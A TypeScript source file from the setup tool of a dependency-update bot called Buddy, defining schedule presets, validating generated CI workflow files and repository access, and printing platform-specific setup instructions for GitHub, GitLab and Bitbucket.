async function includeInGitLabPipeline(result: GeneratedWorkflows, options: GenerateWorkflowsOptions): Promise<void> {
  const file = '.gitlab-ci.yml'
  const existing = fs.existsSync(file) ? fs.readFileSync(file, 'utf8') : null
  if (existing?.includes(PIPELINE_FILES.gitlab))
    return

  // Until setup wrote a file of its own, Buddy's jobs were all this one had.
  const isOldBuddyFile = existing?.startsWith('# Buddy — dependency updates for GitLab') ?? false
  if (existing === null || (isOldBuddyFile && await options.shouldReplace?.(file))) {
    fs.writeFileSync(file, GITLAB_INCLUDE)
    result.written.push(file)
    return
  }

  result.kept.push(file)
  result.notes.push([
    isOldBuddyFile
      ? `Your ${file} has the Buddy jobs of an earlier setup. Replace them with this:`
      : `Add this to your ${file} to run Buddy. If it has an \`include\` already, add the second line to that. If it lists its own \`stages\`, one of them has to be \`test\`:`,
    GITLAB_INCLUDE,
  ].join('\n\n'))
}

export function getWorkflowPreset(useCase: string): WorkflowPreset {
  const presets: Record<string, WorkflowPreset> = {
    'standard': {
      name: 'Standard Project',
      description: 'Daily patch updates, weekly minor updates, monthly major updates',
      templates: {
        daily: true,
        weekly: true,
        monthly: true,
      },
      schedules: {
        dashboard: '0 9 * * 1,3,5',
        updates: '0 9 * * *',
      },
      // The description is the contract: patches daily on the main slot,
      // minors weekly and majors monthly on their own slots below.
      strategy: 'patch',
      autoMerge: false,
      custom: [
        { name: 'weekly-minor', schedule: '0 9 * * 1', strategy: 'minor', autoMerge: false },
        { name: 'monthly-major', schedule: '0 9 1 * *', strategy: 'major', autoMerge: false },
      ],
    },
    'high-frequency': {
      name: 'High Frequency Updates',
      description: 'Check for updates 4 times per day (6AM, 12PM, 6PM, 12AM)',
      templates: {},
      schedules: {
        dashboard: '0 9 * * *',
        // The four custom slots below are the cadence; a fifth catch-all
        // here would double-run beside them with a wider strategy than the
        // preset describes.
        updates: 'manual',
      },
      strategy: 'patch',
      autoMerge: true,
      custom: [
        { name: 'morning-updates', schedule: '0 6 * * *', strategy: 'patch', autoMerge: true, autoMergeStrategy: 'squash' },
        { name: 'noon-updates', schedule: '0 12 * * *', strategy: 'patch', autoMerge: true, autoMergeStrategy: 'squash' },
        { name: 'evening-updates', schedule: '0 18 * * *', strategy: 'patch', autoMerge: true, autoMergeStrategy: 'squash' },
        { name: 'midnight-updates', schedule: '0 0 * * *', strategy: 'minor', autoMerge: false },
      ],
    },
    'security': {
      name: 'Security Focused',
      description: 'Frequent patch updates with security-first approach',
      templates: {},
      schedules: {
        dashboard: '0 9 * * *',
        updates: '0 */4 * * *',
      },
      // "Frequent patch updates": the every-four-hours slot proposes
      // patches and minors wait for the weekly slot. The old
      // security-patches slot duplicated the main cadence and is gone.
      strategy: 'patch',
      autoMerge: true,
      custom: [
        { name: 'weekly-minor', schedule: '0 9 * * 1', strategy: 'minor', autoMerge: false },
      ],
    },
    'minimal': {
      name: 'Minimal Updates',
      description: 'Weekly patch updates, monthly minor/major updates',
      templates: {
        weekly: true,
        monthly: true,
      },
      schedules: {
        dashboard: '0 9 * * 1',
        updates: '0 9 * * 1',
      },
      strategy: 'patch',
      autoMerge: false,
      custom: [
        { name: 'monthly-updates', schedule: '0 9 1 * *', strategy: 'all', autoMerge: false },
      ],
    },
    'docker': {
      name: 'Docker Project',
      description: 'Optimized for containerized applications',
      templates: {
        docker: true,
        weekly: true,
      },
      schedules: {
        dashboard: '0 9 * * 1',
        updates: '0 9 * * 1',
      },
      strategy: 'all',
      autoMerge: false,
      custom: [],
    },
    'monorepo': {
      name: 'Monorepo',
      description: 'Multiple packages in a single repository',
      templates: {
        monorepo: true,
        daily: true,
      },
      schedules: {
        dashboard: '0 9 * * *',
        updates: '0 9 * * *',
      },
      strategy: 'all',
      autoMerge: false,
      custom: [],
    },
    'testing': {
      name: 'Development/Testing',
      description: 'A dry run every 20 minutes, and manual runs for real',
      templates: {},
      schedules: {
        dashboard: 'manual',
        updates: '*/20 * * * *',
      },
      strategy: 'patch',
      dryRun: true,
      autoMerge: false,
      custom: [],
    },
    'custom': {
      name: 'Custom Configuration',
      description: 'Create your own update schedule',
      templates: {},
      schedules: {
        dashboard: 'manual',
        updates: 'manual',
      },
      strategy: 'all',
      autoMerge: false,
      custom: [],
    },
  }

  return Object.hasOwn(presets, useCase)
    ? { key: useCase, ...presets[useCase]! }
    : { key: 'standard', ...presets.standard! }
}

/** What `--preset` accepts. */
export const WORKFLOW_PRESETS: string[] = ['standard', 'high-frequency', 'security', 'minimal', 'docker', 'monorepo', 'testing', 'custom']

/** Every preset by key, with the name it goes by in generated files. */
const PRESET_NAMES = Object.fromEntries(WORKFLOW_PRESETS.map(key => [key, getWorkflowPreset(key).name]))

/**
 * The preset an earlier setup generated this repository's workflows with.
 *
 * @returns The preset's key, or null when there are none or it is not recorded
 */
export function installedPreset(): string | null {
  return Object.values(PIPELINE_FILES).map(file => presetOf(file, PRESET_NAMES)).find(preset => preset !== null) ?? null
}

// Enhanced testing and validation functions
export async function validateWorkflowGeneration(workflowContent: string): Promise<ValidationResult> {
  const result: ValidationResult = {
    success: true,
    errors: [],
    warnings: [],
    suggestions: [],
  }

  let workflow: { name?: unknown, on?: unknown, permissions?: unknown, jobs?: Record<string, { needs?: string | string[], permissions?: unknown }> } | null
  try {
    workflow = Bun.YAML.parse(workflowContent) as typeof workflow
  }
  catch (error) {
    result.errors.push(`Workflow is not valid YAML: ${formatError(error)}`)
    result.success = false
    return result
  }

  for (const [field, kind] of [['name', 'field'], ['on', 'trigger field'], ['jobs', 'field']] as const) {
    if (!workflow?.[field])
      result.errors.push(`Workflow missing required "${field}" ${kind}`)
  }

  const jobs = Object.entries(workflow?.jobs ?? {})
  for (const [name, job] of jobs) {
    // GitHub refuses the whole file over one of these.
    for (const needed of [job?.needs ?? []].flat().filter(needed => !workflow?.jobs?.[needed]))
      result.errors.push(`Job "${name}" needs "${needed}", which does not exist`)
  }

  // Check for security best practices
  // eslint-disable-next-line no-template-curly-in-string
  if (workflowContent.includes('${{ secrets.GITHUB_TOKEN }}')) {
    result.suggestions.push('Using default GITHUB_TOKEN. Consider using a Personal Access Token for full functionality.')
  }

  if (!workflow?.permissions && jobs.some(([, job]) => !job?.permissions)) {
    result.warnings.push('Workflow permissions not explicitly defined. This may cause issues.')
  }

  // Check for required buddy steps
  if (!/bunx\s+(?:--bun\s+)?@buddysh\/buddy\b/.test(workflowContent)) {
    result.errors.push('Workflow missing buddy execution commands')
  }

  result.success = result.errors.length === 0
  return result
}

/**
 * Check a file setup wrote, whichever platform it is for.
 *
 * @param file - Path of the file
 * @param content - What was written
 */
export async function validatePipelineFile(file: string, content: string): Promise<ValidationResult> {
  if (file.startsWith('.github/'))
    return validateWorkflowGeneration(content)

  const errors: string[] = []
  try {
    Bun.YAML.parse(content)
  }
  catch (error) {
    errors.push(`${file} is not valid YAML: ${formatError(error)}`)
  }
  return { success: errors.length === 0, errors, warnings: [], suggestions: [] }
}

export async function validateRepositoryAccess(repoInfo: RepositoryInfo): Promise<ValidationResult> {
  const result: ValidationResult = {
    success: true,
    errors: [],
    warnings: [],
    suggestions: [],
  }

  const provider = repoInfo.provider ?? 'github'
  if (provider !== 'github') {
    result.suggestions.push(`Skipped GitHub API access check for ${provider} repository (${repoInfo.owner}/${repoInfo.name}).`)
    return result
  }

  try {
    // Authenticate when a token is present: an anonymous request reports a
    // private repository as 404, which reads as "repository not found" and
    // sends users chasing a typo that isn't there.
    const headers: Record<string, string> = {
      'Accept': 'application/vnd.github.v3+json',
      'User-Agent': 'buddy',
    }
    const token = process.env.BUDDY_TOKEN || process.env.GITHUB_TOKEN || process.env.GH_TOKEN
    if (token)
      headers.Authorization = `Bearer ${token}`

    const response = await fetchWithTimeout(
      `${getGitHubApiUrl({ repository: { provider, owner: repoInfo.owner, name: repoInfo.name, apiUrl: repoInfo.apiUrl } })}/repos/${repoInfo.owner}/${repoInfo.name}`,
      { headers },
    )

    if (response.status === 404) {
      result.errors.push(token
        ? 'Repository not found or not accessible with the configured token'
        : 'Repository not found. If it is private, set GITHUB_TOKEN and retry.')
      result.success = false
      return result
    }

    if (response.status === 403) {
      result.errors.push('Access forbidden. Check repository permissions.')
      result.success = false
      return result
    }

    if (response.ok) {
      const repoData = await response.json() as {
        archived?: boolean
        private?: boolean
        has_issues?: boolean
        permissions?: { push?: boolean }
      }

      // Check repository properties
      if (repoData.archived) {
        result.warnings.push('Repository is archived. Updates may not be useful.')
      }

      if (repoData.private) {
        result.suggestions.push('Private repository detected. Ensure token has appropriate access.')
      }

      if (!repoData.has_issues) {
        result.warnings.push('Issues are disabled. Dashboard functionality will not work.')
      }

      if (!repoData.permissions?.push) {
        result.warnings.push('Limited repository permissions detected. Some features may not work.')
      }
    }
  }
  catch {
    result.warnings.push('Could not validate repository access. Network or API issues.')
  }

  return result
}

export function displayValidationResults(results: ValidationResult, title: string): void {
  getDefaultLogger().info(`\n${title}:`)

  if (results.errors.length > 0) {
    getDefaultLogger().info('❌ Errors:')
    results.errors.forEach(error => getDefaultLogger().info(`   • ${error}`))
  }

  if (results.warnings.length > 0) {
    getDefaultLogger().info('⚠️  Warnings:')
    results.warnings.forEach(warning => getDefaultLogger().info(`   • ${warning}`))
  }

  if (results.suggestions.length > 0) {
    getDefaultLogger().info('💡 Suggestions:')
    results.suggestions.forEach(suggestion => getDefaultLogger().info(`   • ${suggestion}`))
  }

  if (results.errors.length === 0 && results.warnings.length === 0) {
    getDefaultLogger().info('✅ All checks passed!')
  }
}

const DAILY = { name: 'daily-patch', schedule: '0 9 * * *', strategy: 'patch' }
const WEEKLY = { name: 'weekly-minor', schedule: '0 9 * * 1', strategy: 'minor' }
const MONTHLY = { name: 'monthly-major', schedule: '0 9 1 * *', strategy: 'major' }
const EVERYTHING = { name: 'weekly-updates', schedule: '0 9 * * 1', strategy: 'all' }

/** The updates each built-in template stands for. */
const TEMPLATE_SCHEDULES: Record<keyof WorkflowPreset['templates'], Array<Pick<WorkflowPreset['custom'][number], 'name' | 'schedule' | 'strategy'>>> = {
  daily: [DAILY],
  weekly: [WEEKLY],
  monthly: [MONTHLY],
  comprehensive: [DAILY, WEEKLY, MONTHLY],
  docker: [EVERYTHING],
  monorepo: [EVERYTHING],
}

export async function setupCustomWorkflow(preset: WorkflowPreset, _logger: Logger): Promise<void> {
  const templates = await multiselect<keyof WorkflowPreset['templates']>({
    message: 'Which built-in workflow templates would you like to enable?',
    options: [
      { label: 'Daily Updates', hint: 'Run patch updates daily', value: 'daily' },
      { label: 'Weekly Updates', hint: 'Run minor updates weekly', value: 'weekly' },
      { label: 'Monthly Updates', hint: 'Run major updates monthly', value: 'monthly' },
      { label: 'Comprehensive', hint: 'All-in-one workflow', value: 'comprehensive' },
      { label: 'Docker Support', hint: 'Container-optimized workflows', value: 'docker' },
      { label: 'Monorepo Support', hint: 'Multi-package workflows', value: 'monorepo' },
    ],
    required: false,
  })
  if (!Array.isArray(templates)) return
  preset.custom ??= []
  for (const template of templates) {
    preset.templates[template] = true
    // `templates` are separate files. The main workflow needs the schedule too.
    for (const slot of TEMPLATE_SCHEDULES[template]) {
      if (!preset.custom.some(({ schedule }) => schedule === slot.schedule))
        preset.custom.push({ ...slot, autoMerge: false })
    }
  }

  const addCustom = await confirm({
    message: 'Would you like to add custom workflow schedules?',
    initialValue: false,
  })
  if (addCustom !== true) return

  let addMore: boolean
  do {
    const name = await askText({
      message: 'Workflow name (e.g., "security-updates"):',
      validate: value => value?.length ? undefined : 'Name is required',
    })
    if (typeof name !== 'string') return
    let schedule = await select<string>({
      message: 'Update frequency:',
      options: [
        { label: 'Every 6 hours', value: '0 */6 * * *' },
        { label: 'Twice daily (9AM, 9PM)', value: '0 9,21 * * *' },
        { label: 'Daily at 9AM', value: '0 9 * * *' },
        { label: 'Weekly (Monday 9AM)', value: '0 9 * * 1' },
        { label: 'Custom cron expression', value: 'custom' },
      ],
    })
    if (schedule === 'custom') {
      schedule = await askText({
        message: 'Enter cron expression (e.g., "0 */4 * * *"):',
        validate: (value) => {
          if (!value?.trim())
            return 'Cron expression is required'
          return isCron(value) ? undefined : 'Use five fields: minute, hour, day of month, month, day of week'
        },
      })
    }
    if (typeof schedule !== 'string') return
    const strategy = await select({
      message: 'Update strategy:',
      options: [
        { label: 'Patch only (safest)', value: 'patch' },
        { label: 'Minor + Patch', value: 'minor' },
        { label: 'All updates', value: 'all' },
      ],
    })
    if (typeof strategy !== 'string') return
    const autoMerge = await confirm({
      message: 'Enable auto-merge for this workflow?',
      initialValue: false,
    })
    if (typeof autoMerge !== 'boolean') return

    let autoMergeStrategy: string | undefined
    if (autoMerge) {
      const selected = await select({
        message: 'Auto-merge strategy:',
        initialValue: 'squash',
        options: [
          { label: 'Squash and merge (recommended)', value: 'squash' },
          { label: 'Create a merge commit', value: 'merge' },
          { label: 'Rebase and merge', value: 'rebase' },
        ],
      })
      if (typeof selected !== 'string') return
      autoMergeStrategy = selected
    }

    preset.custom.push({ name, schedule, strategy, autoMerge, autoMergeStrategy })

    addMore = await confirm({
      message: 'Add another custom workflow?',
      initialValue: false,
    }) === true
  } while (addMore)
}

/**
 * Say what setup did and what is left to do.
 *
 * @param repoInfo - The repository, whose platform decides the steps
 * @param hasCustomToken - Whether a personal access token is set up
 * @param workflows - What {@link generateCoreWorkflows} reported
 */
export async function showFinalInstructions(
  repoInfo: RepositoryInfo,
  hasCustomToken: boolean,
  workflows: GeneratedWorkflows = { written: [], kept: [], notes: [] },
): Promise<void> {
  const say = (line: string): void => getDefaultLogger().info(line)
  const provider = repoInfo.provider ?? 'github'
  const configPath = findConfigFile() ?? (isStacksProject() ? 'config/buddy-bot.ts' : 'buddy.config.ts')

  for (const file of workflows.written)
    say(`✅ ${file}`)
  for (const file of workflows.kept)
    say(`⏭️  ${file} (yours, not changed)`)
  say(`📁 Configuration file: ${configPath}`)

  for (const note of workflows.notes)
    say(`\n📝 ${note}`)

  say(`\n🚀 Next Steps:`)
  say(`1. Review and commit the generated files`)
  say(`   git add ${[...workflows.written, configPath].join(' ')}`)
  say(`   git commit -m "Add Buddy dependency management workflows"`)
  say(`   git push`)

  if (provider === 'gitlab') {
    say(`\n2. 🔑 Add a CI/CD variable GITLAB_TOKEN (Settings → CI/CD → Variables):`)
    say(`   • a Project or Group Access Token with the api and write_repository scopes`)
    say(`\n3. 🕐 Create a schedule for each of these (Build → Pipeline schedules), with the variable it names:`)
    say(`   • BUDDY_JOB=update      ${(workflows.schedule ?? DEFAULT_SCHEDULE).update}`)
    say(`   • BUDDY_JOB=dashboard   ${(workflows.schedule ?? DEFAULT_SCHEDULE).dashboard}`)
    say(`   • BUDDY_JOB=check       ${workflows.schedule?.check ?? DEFAULT_SCHEDULE.check} (rebase boxes; GitLab starts nothing when a description is edited)`)
    say(`\n🎉 Setup Complete! Buddy starts with the first of those schedules.`)
  }
  else if (provider === 'bitbucket') {
    say(`\n2. 🔑 Add a secured repository variable BITBUCKET_TOKEN (Repository settings → Repository variables):`)
    say(`   • a Repository Access Token with pullrequest:write and repository:write`)
    say(`\n3. 🕐 Create a schedule for the buddy-update pipeline (Repository settings → Pipelines → Schedules)`)
    say(`\n🎉 Setup Complete! Buddy starts with the first of those schedules.`)
  }
  else {
    if (hasCustomToken) {
      say(`\n2. 🔑 Complete your token setup:`)
      say(`   ✅ Your Personal Access Token should be configured as:`)
      say(`      • Organization secret: BUDDY_TOKEN (recommended), or`)
      say(`      • Repository secret: BUDDY_TOKEN`)
      say(`   💡 The workflows will automatically detect and use your token`)
    }
    else {
      say(`\n2. ⚠️  Using default GITHUB_TOKEN (limited functionality):`)
      say(`   • Dependency updates: ✅ Will work`)
      say(`   • Dashboard creation: ✅ Will work`)
      say(`   • Workflow file updates: ❌ Won't work`)
      say(`   💡 Consider setting up a Personal Access Token later for full functionality`)
    }

    say(`\n3. 🔧 Configure repository permissions:`)
    say(`   - Go to: ${gitHubServerFor(repoInfo)}/${repoInfo.owner}/${repoInfo.name}/settings/actions`)
    say(`   - Under "Workflow permissions":`)
    say(`     ✅ Select "Read and write permissions"`)
    say(`     ✅ Check "Allow GitHub Actions to create and approve pull requests"`)
    say(`   - Click "Save"`)
    say(`\n🎉 Setup Complete!`)
    say(`💡 Once they are on your default branch, the workflows run on their schedule`)
  }
  say(`🔗 Learn more: https://buddy.sh`)
}
